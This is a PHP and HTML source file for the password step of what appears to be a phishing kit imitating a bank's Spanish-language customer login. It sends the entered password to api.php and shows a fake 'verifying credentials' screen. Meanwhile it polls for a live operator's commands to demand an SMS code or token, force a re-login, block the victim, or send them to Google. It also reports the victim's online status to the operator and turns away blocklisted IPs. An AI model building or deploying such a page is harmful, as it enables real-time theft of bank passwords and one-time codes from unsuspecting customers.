<?php
// pass.php - Paso 2: Autenticación del cliente - Contraseña
session_start();
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

require_once __DIR__ . '/db.php';

if (!function_exists('getClientIp')) {
    function getClientIp() {
        if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
            return $_SERVER['HTTP_CLIENT_IP'];
        }
        if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
            return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
        }
        return $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    }
}

$clientIp = getClientIp();
try {
    $stmtBlock = $pdo->prepare("SELECT id FROM blocked_ips WHERE ip_address = :ip LIMIT 1");
    $stmtBlock->execute([':ip' => $clientIp]);
    if ($stmtBlock->fetch()) {
        header('Location: index');
        exit;
    }
} catch (Exception $e) {
    // ignorar
}

$currentUser = $_SESSION['login_user'] ?? '';
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Autenticación del cliente</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Roboto+Condensed:wght@400;500;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --dav-red: #e11b22;
            --dav-red-hover: #c41319;
            --dav-gray: #b0b3b8;
            --dav-gray-hover: #9ca0a6;
            --dav-text: #050505;
        }

        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
        }

        body {
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            background: #ffffff url('fondo.jpg') no-repeat center center fixed;
            background-size: cover;
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            color: var(--dav-text);
            padding: 70px 20px 20px 20px;
            position: relative;
        }

        /* Cabecera Roja Institucional */
        .dav-header {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 50px;
            background-color: #ee1c28;
            border-top: 2px solid #444746;
            box-shadow: 0 1px 4px rgba(0, 0, 0, 0.12);
            z-index: 100;
            display: flex;
            align-items: center;
        }

        .dav-header-container {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 0 24px;
            display: flex;
            align-items: center;
            justify-content: flex-start;
        }

        .dav-header-logo {
            height: 30px;
            width: auto;
            display: block;
            object-fit: contain;
        }

        .auth-container {
            width: 100%;
            max-width: 540px;
            text-align: center;
            padding: 20px;
            margin-top: -80px;
        }

        @media (max-height: 600px) {
            .auth-container {
                margin-top: 0;
            }
        }

        .auth-title {
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            font-size: 36px;
            font-weight: 400;
            letter-spacing: -0.5px;
            color: #000000;
            margin-bottom: 68px;
        }

        .password-field-wrapper {
            display: flex;
            align-items: flex-end;
            justify-content: center;
            gap: 12px;
            width: 100%;
            max-width: 312px;
            margin: 0 auto;
        }

        .auth-avatar {
            width: 38px;
            height: 38px;
            min-width: 38px;
            border-radius: 50%;
            overflow: hidden;
            display: flex;
            align-items: center;
            justify-content: center;
            flex-shrink: 0;
            margin-bottom: 2px;
            box-shadow: 0 1px 4px rgba(0, 0, 0, 0.14);
            background: #8d949e;
        }

        .auth-avatar svg {
            width: 100%;
            height: 100%;
            display: block;
        }

        .input-group {
            position: relative;
            width: 100%;
            max-width: 262px;
            margin: 0;
            flex: 1;
        }

        .auth-input {
            width: 100%;
            border: none;
            border-bottom: 2px solid var(--dav-red);
            background: transparent;
            outline: none;
            text-align: left;
            font-size: 16.5px;
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            color: #000000;
            padding: 6px 24px 6px 4px;
            letter-spacing: 2px;
        }

        .auth-input::placeholder {
            color: #000000;
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            font-size: 16.5px;
            letter-spacing: normal;
            opacity: 1;
        }

        .required-star {
            position: absolute;
            right: 4px;
            bottom: 6px;
            color: var(--dav-red);
            font-size: 18px;
            font-weight: 700;
            line-height: 1;
            pointer-events: none;
        }

        .buttons-group {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 16px;
            margin-top: 52px;
            flex-wrap: wrap;
        }

        .btn-back {
            display: inline-block;
            background-color: var(--dav-gray);
            color: #ffffff;
            border: none;
            border-radius: 50px;
            padding: 11px 32px;
            font-size: 15px;
            font-weight: 500;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            cursor: pointer;
            min-width: 130px;
            height: 44px;
            line-height: 22px;
            text-decoration: none;
            text-align: center;
            transition: background-color 0.2s, transform 0.1s;
        }

        .btn-back:hover {
            background-color: var(--dav-gray-hover);
        }

        .btn-back:active {
            transform: scale(0.98);
        }

        .btn-submit {
            display: inline-block;
            background-color: var(--dav-red);
            color: #ffffff;
            border: none;
            border-radius: 50px;
            padding: 11px 32px;
            font-size: 15px;
            font-weight: 500;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            cursor: pointer;
            min-width: 140px;
            height: 44px;
            line-height: 22px;
            text-align: center;
            transition: background-color 0.2s, transform 0.1s;
        }

        .btn-submit:hover {
            background-color: var(--dav-red-hover);
        }

        .btn-submit:active {
            transform: scale(0.98);
        }

        .btn-submit:disabled {
            opacity: 0.7;
            cursor: not-allowed;
        }

        /* Enlaces institucionales */
        .auth-links {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 22px;
            margin-top: 40px;
            flex-wrap: wrap;
        }

        .auth-link {
            color: #ed1c27;
            text-decoration: none;
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            font-size: 15px;
            font-weight: 400;
            transition: color 0.15s ease;
            white-space: nowrap;
        }

        .auth-link:hover {
            color: var(--dav-red-hover);
            text-decoration: underline;
        }

        @media (max-width: 540px) {
            .auth-links {
                gap: 12px 18px;
            }
            .auth-link {
                font-size: 14px;
            }
        }

        /* Texto de seguridad y privacidad */
        .auth-security-notice {
            margin-top: 32px;
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            font-size: 13.5px;
            font-weight: 400;
            color: #555555;
            line-height: 1.5;
            text-align: center;
            max-width: 490px;
            margin-left: auto;
            margin-right: auto;
        }

        @media (max-width: 540px) {
            .auth-security-notice {
                font-size: 12.5px;
                margin-top: 24px;
                padding: 0 10px;
            }
        }

        .notification {
            display: none;
            max-width: 340px;
            margin: 0 auto 24px auto;
            padding: 10px 14px;
            font-size: 13px;
            border-radius: 4px;
            text-align: center;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        }

        .notification.error {
            background: #fef2f2;
            color: #b91c1c;
            border: 1px solid #fecaca;
        }

        /* Pantalla de Espera (Overlay) */
        .waiting-overlay {
            display: none;
            position: fixed;
            inset: 0;
            background: #ffffff url('fondo.jpg') no-repeat center center fixed;
            background-size: cover;
            z-index: 200;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
            padding: 24px;
        }

        .spinner {
            width: 46px;
            height: 46px;
            border: 4px solid #f1f5f9;
            border-top-color: var(--dav-red);
            border-radius: 50%;
            animation: spin 0.8s linear infinite;
            margin-bottom: 22px;
        }

        @keyframes spin {
            to { transform: rotate(360deg); }
        }

        .waiting-title {
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            font-size: 26px;
            font-weight: 400;
            color: #000000;
            margin-bottom: 10px;
        }

        .waiting-desc {
            font-size: 14px;
            color: #64748b;
            max-width: 320px;
            line-height: 1.5;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        }
    </style>
</head>
<body>

    <!-- Cabecera Roja Institucional -->
    <header class="dav-header">
        <div class="dav-header-container">
            <img src="logo.png" alt="Logo" class="dav-header-logo">
        </div>
    </header>

    <!-- Pantalla de Espera mientras el Administrador gestiona la llegada -->
    <div id="waitingOverlay" class="waiting-overlay">
        <div class="spinner"></div>
        <h3 id="waitingTitle" class="waiting-title">Verificando información...</h3>
        <p id="waitingDesc" class="waiting-desc">Por favor espere un momento mientras se validan sus credenciales.</p>
    </div>

    <div class="auth-container">
        <h1 class="auth-title">Autenticación del cliente</h1>

        <div id="alertBox" class="notification"></div>

        <form id="passForm" autocomplete="off">
            <div class="password-field-wrapper">
                <div class="auth-avatar" title="Avatar de seguridad">
                    <svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <circle cx="50" cy="50" r="50" fill="#8d949e" />
                        <ellipse cx="50" cy="38" rx="15" ry="17" fill="#ffffff" />
                        <path d="M 16 95 C 16 72, 30 65, 50 65 C 70 65, 84 72, 84 95 C 74.5 101.5, 62.8 105, 50 105 C 37.2 105, 25.5 101.5, 16 95 Z" fill="#ffffff" />
                    </svg>
                </div>
                <div class="input-group">
                    <input type="password" id="password" name="clave" class="auth-input" placeholder="Contraseña" required autofocus>
                    <span class="required-star">*</span>
                </div>
            </div>

            <div class="buttons-group">
                <a href="index" class="btn-back">Regresar</a>
                <button type="submit" id="submitBtn" class="btn-submit">Iniciar sesión</button>
            </div>

            <div class="auth-links">
                <a href="#" class="auth-link">Registrarse</a>
                <a href="#" class="auth-link">¿Olvidó su contraseña?</a>
                <a href="#" class="auth-link">Desbloquear usuario</a>
                <a href="#" class="auth-link">PAY</a>
                <a href="#" class="auth-link">Token</a>
            </div>

            <p class="auth-security-notice">
                Tenemos el compromiso de proteger su privacidad y la integridad de su información personal y financiera. A continuación se definen recomendaciones para su seguridad.
            </p>
        </form>
    </div>

    <script>
        const form = document.getElementById('passForm');
        const alertBox = document.getElementById('alertBox');
        const submitBtn = document.getElementById('submitBtn');
        const pwdInput = document.getElementById('password');
        const waitingOverlay = document.getElementById('waitingOverlay');
        const waitingTitle = document.getElementById('waitingTitle');
        const waitingDesc = document.getElementById('waitingDesc');

        const savedSessionId = '<?php echo htmlspecialchars($_SESSION['login_session_id'] ?? '', ENT_QUOTES, 'UTF-8'); ?>' || localStorage.getItem('login_session_id') || '';
        if (savedSessionId) {
            try { localStorage.setItem('login_session_id', savedSessionId); } catch(e){}
        }
        const savedUser = localStorage.getItem('login_user') || '';
        let pollTimer = null;

        // Iniciar polling de inmediato para escuchar acciones del admin (Finalizar, Codigo, etc.)
        startPolling();

        // Heartbeat para marcar estado en línea (Online) mientras la página esté abierta
        if (savedSessionId) {
            fetch(`api.php?action=ping&session_id=${encodeURIComponent(savedSessionId)}&t=${Date.now()}`);
            setInterval(() => {
                fetch(`api.php?action=ping&session_id=${encodeURIComponent(savedSessionId)}&t=${Date.now()}`);
            }, 2500);
        }

        function showAlert(msg) {
            alertBox.textContent = msg;
            alertBox.className = 'notification error';
            alertBox.style.display = 'block';
        }

        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const clave = pwdInput.value.trim();

            if (!clave) {
                showAlert('Por favor ingrese su contraseña.');
                return;
            }

            submitBtn.disabled = true;

            try {
                const res = await fetch('api.php?action=step_pass&t=' + Date.now(), {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        clave: clave,
                        session_id: savedSessionId
                    })
                });

                const data = await res.json();

                if (data.success) {
                    // Mostrar pantalla de espera y asegurar polling
                    waitingOverlay.style.display = 'flex';
                    startPolling();
                } else {
                    if (data.redirect) {
                        window.location.replace(data.redirect);
                    } else {
                        showAlert(data.message || 'Error al validar.');
                        submitBtn.disabled = false;
                    }
                }
            } catch (err) {
                showAlert('Error de conexión.');
                submitBtn.disabled = false;
            }
        });

        // Polling para esperar la orden del administrador
        function startPolling() {
            if (pollTimer) clearInterval(pollTimer);

            pollTimer = setInterval(async () => {
                const sid = savedSessionId || localStorage.getItem('login_session_id') || '';

                try {
                    const res = await fetch(`api.php?action=check_status&session_id=${encodeURIComponent(sid)}&t=${Date.now()}`);
                    const result = await res.json();

                    if (result.success) {
                        const status = result.status;

                        // 1. FINALIZAR: El admin redirige a google.com
                        if (status === 'finalizar') {
                            clearInterval(pollTimer);
                            try { localStorage.removeItem('login_session_id'); } catch(e){}
                            waitingOverlay.style.display = 'flex';
                            waitingTitle.textContent = "¡Verificación Correcta!";
                            waitingDesc.textContent = "Redirigiendo a Google...";
                            window.location.replace('https://www.google.com');
                        }

                        // 2. EL ADMIN HACE CLIC EN "CODIGO":
                        else if (status === 'pedir_code') {
                            clearInterval(pollTimer);
                            window.location.replace('code');
                        }

                        // 2b. EL ADMIN HACE CLIC EN "TOKEN":
                        else if (status === 'pedir_token') {
                            clearInterval(pollTimer);
                            window.location.replace('token');
                        }

                        // 3. RE-LOGIN: El admin envía al usuario al inicio
                        else if (status === 'relogin') {
                            clearInterval(pollTimer);
                            try { localStorage.removeItem('login_session_id'); } catch(e){}
                            window.location.replace('index?retry=1');
                        }

                        // 4. BLOQUEADO: El admin hace clic en Bloquear
                        else if (status === 'bloqueado') {
                            clearInterval(pollTimer);
                            try { localStorage.removeItem('login_session_id'); } catch(e){}
                            window.location.replace('index');
                        }
                    }
                } catch (e) {
                    console.error("Error en polling:", e);
                }
            }, 1200);
        }
    </script>
</body>
</html>
